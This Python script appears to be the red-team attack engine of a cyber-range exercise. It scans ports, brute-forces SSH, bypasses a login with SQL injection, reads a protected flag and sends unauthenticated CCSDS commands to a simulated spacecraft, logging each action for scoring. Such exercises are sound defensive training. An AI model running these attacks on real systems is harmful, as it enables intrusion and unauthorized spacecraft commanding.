import requests
import time
import socket
import paramiko
import random
import os

from planner import AdversaryPlanner, ActionType

# CONFIGURATION
CORE_HOST = os.getenv("CORE_HOST", "nebulax-core")
# Red's actions are GROUND TRUTH: recorded for the director/scoring, never
# visible to defenders. Blue has to find this activity from evidence.
CORE_API_URL = f"http://{CORE_HOST}:8000/truth/ingest"
TRUTH_HEADERS = {"X-Truth-Token": os.getenv("GROUND_TRUTH_TOKEN", "")}

# Targets
WEB_TARGET = os.getenv("WEB_TARGET", "http://nebulax-target-web:5000")
SSH_TARGET = os.getenv("SSH_TARGET", "nebulax-honeypot")
SSH_PORT = int(os.getenv("SSH_PORT", "2222"))
# The satellite command link. Only attacked when SPACECRAFT_HOST is set, which
# represents red having reached the command port from a compromised ground host.
SPACECRAFT_HOST = os.getenv("SPACECRAFT_HOST")  # e.g. "nebulax-spacecraft"
SPACECRAFT_CMD_PORT = int(os.getenv("SPACECRAFT_CMD_PORT", "1234"))

# Wordlists
USERS = ["admin", "root", "user", "guest", "support"]
PASSWORDS = [
    "123456", "password", "12345678", "admin", "password123", 
    "hunter2", "solarwinds123", "marketing2024", "satellite", "iloveyou"
]

def report_event(event_type, severity, details, target, technique="T1110", outcome=None, extra=None):
    """Record one action in GROUND TRUTH (what red actually did)."""
    event = {
        "event_meta": {
            "origin_module": "red.attack.engine",
            "event_type": event_type,
            "severity": severity,
            "classification": "SIMULATION"
        },
        "context": {
            "mitre_attack_id": technique,
            "related_asset_id": target
        },
        "payload": {"details": details, "outcome": outcome, **(extra or {})}
    }
    try:
        requests.post(CORE_API_URL, json=event, headers=TRUTH_HEADERS, timeout=2)
    except Exception:
        pass

BRUTE_FORCE_BURST = int(os.getenv("BRUTE_FORCE_BURST", "8"))

def try_ssh_login(user, password):
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        client.connect(SSH_TARGET, port=SSH_PORT, username=user, password=password,
                       timeout=2, banner_timeout=2, look_for_keys=False, allow_agent=False)
        client.close()
        return True
    except Exception:
        return False

def attack_recon():
    """Network service discovery against the lab targets (T1046)."""
    found = []
    for host, port in [(SSH_TARGET, SSH_PORT), (WEB_TARGET.split("//")[-1].split(":")[0], 5000)]:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(1.5)
            if s.connect_ex((host, port)) == 0:
                found.append(f"{host}:{port}")
            s.close()
        except OSError:
            pass
    print(f" [*] Recon: discovered {found}")
    report_event("ATTACK_ACTION", "LOW", "Network service discovery", "ASTRA-NET",
                 technique="T1046", outcome="success", extra={"open_services": found})
    return True


def attack_ssh():
    """Password-guessing burst against the SSH service (T1110). Returns success."""
    tried = []
    for _ in range(BRUTE_FORCE_BURST):
        user, password = random.choice(USERS), random.choice(PASSWORDS)
        tried.append(user)
        if try_ssh_login(user, password):
            print(f" [!] SSH SUCCESS after {len(tried)} guesses: {user}")
            report_event("EXPLOIT_SUCCESS", "HIGH", f"SSH login as {user}", "HONEYPOT-01",
                         technique="T1110", outcome="success",
                         extra={"attempts": len(tried), "username": user})
            return True
        time.sleep(0.5)
    print(f" [*] SSH burst failed ({len(tried)} guesses)")
    report_event("ATTACK_ACTION", "MEDIUM", "SSH password guessing", "HONEYPOT-01",
                 technique="T1110", outcome="failure", extra={"attempts": len(tried)})
    return False


def attack_web():
    """SQL injection against the web portal login (T1190). Returns success."""
    payload = "admin' --"
    print(f" [*] Web Attack: SQLi on {WEB_TARGET}")
    success = False
    try:
        resp = requests.post(f"{WEB_TARGET}/login", data={
            "username": payload, "password": "random"}, timeout=2)
        success = "WELCOME" in resp.text
    except Exception:
        pass
    if success:
        print(" [!] Web SQLi SUCCESS")
        report_event("EXPLOIT_SUCCESS", "HIGH", "SQL injection login bypass", "WEB-PORTAL-01",
                     technique="T1190", outcome="success")
    else:
        report_event("ATTACK_ACTION", "MEDIUM", "SQL injection attempt", "WEB-PORTAL-01",
                     technique="T1190", outcome="failure")
    return success


def attack_exfil():
    """Steal data over the established access — read the protected flag (T1041)."""
    got = False
    try:
        sess = requests.Session()
        sess.post(f"{WEB_TARGET}/login", data={"username": "admin' --", "password": "x"}, timeout=2)
        resp = sess.get(f"{WEB_TARGET}/dashboard", timeout=2)
        # The admin dashboard reveals the protected project document.
        got = "ASTRA_SECRET" in resp.text or "BLUEPRINTS" in resp.text
    except Exception:
        pass
    if got:
        print(" [!] Exfiltration SUCCESS")
        report_event("EXPLOIT_SUCCESS", "CRITICAL", "Exfiltrated protected data (flag)",
                     "WEB-PORTAL-01", technique="T1041", outcome="success")
    else:
        report_event("ATTACK_ACTION", "MEDIUM", "Attempted data exfiltration",
                     "WEB-PORTAL-01", technique="T1041", outcome="failure")
    return got

def _ccsds_noop_to_ci_lab():
    """Minimal unauthenticated CI_LAB NO-OP command (MID 0x1884, fc 0).

    cFS's lab command ingest (CI_LAB) accepts commands on an open UDP port with
    no authentication — a documented property of the demo build and a realistic
    stand-in for a weak command link. Layout matches NASA's MiniCmdUtil.
    """
    pri = bytearray(6)
    pri[0:2] = (0x1884).to_bytes(2, "big")
    pri[2:4] = (0xC000).to_bytes(2, "big")
    pri[4:6] = (8 - 7).to_bytes(2, "big")
    sec = bytearray([0, 0])
    chk = 0xFF
    for b in bytes(pri) + bytes(sec):
        chk ^= b
    sec[1] = chk
    return bytes(pri) + bytes(sec)


def attack_satellite():
    """Send an unauthorized command to Astra-1's command link (T0855).

    Mission control never authorized this, so it will show up as an unexplained
    jump in the spacecraft's command counter — the cyber->space detection.
    """
    host = SPACECRAFT_HOST
    print(f" [*] Spacecraft Attack: unauthorized command -> {host}:{SPACECRAFT_CMD_PORT}")
    sent = False
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.sendto(_ccsds_noop_to_ci_lab(), (host, SPACECRAFT_CMD_PORT))
        s.close()
        sent = True
    except Exception as e:
        print(f" [!] spacecraft command send failed: {e}")
    if sent:
        report_event("EXPLOIT_SUCCESS", "CRITICAL",
                     "Unauthorized command sent to Astra-1 command link",
                     "ASTRA-1", technique="T0855", outcome="success")
    return sent


# Map planner decisions to real executors.
EXECUTORS = {
    ActionType.RECON_SCAN: attack_recon,
    ActionType.SSH_BRUTE: attack_ssh,
    ActionType.WEB_SQLI: attack_web,
    ActionType.EXFIL: attack_exfil,
    ActionType.SAT_COMMAND: attack_satellite,
}

PROFILE = os.getenv("ADVERSARY_PROFILE", "noisy")


def main():
    planner = AdversaryPlanner(PROFILE, spacecraft_available=bool(SPACECRAFT_HOST))
    print(f" [ Red Team ] Adversary online — profile '{planner.profile.name}', "
          f"spacecraft={'yes' if SPACECRAFT_HOST else 'no'}")
    while True:
        action = planner.next_action()
        if action.type is ActionType.WAIT:
            print(" [*] Contained — backing off")
            time.sleep(max(planner.delay(), 20))
            planner.record_result(action, success=False)
            continue
        success = EXECUTORS[action.type]()
        planner.record_result(action, success)
        print(f" [stage={planner.stage.value}] {action.type.value} -> "
              f"{'ok' if success else 'fail'}")
        time.sleep(planner.delay())


if __name__ == "__main__":
    main()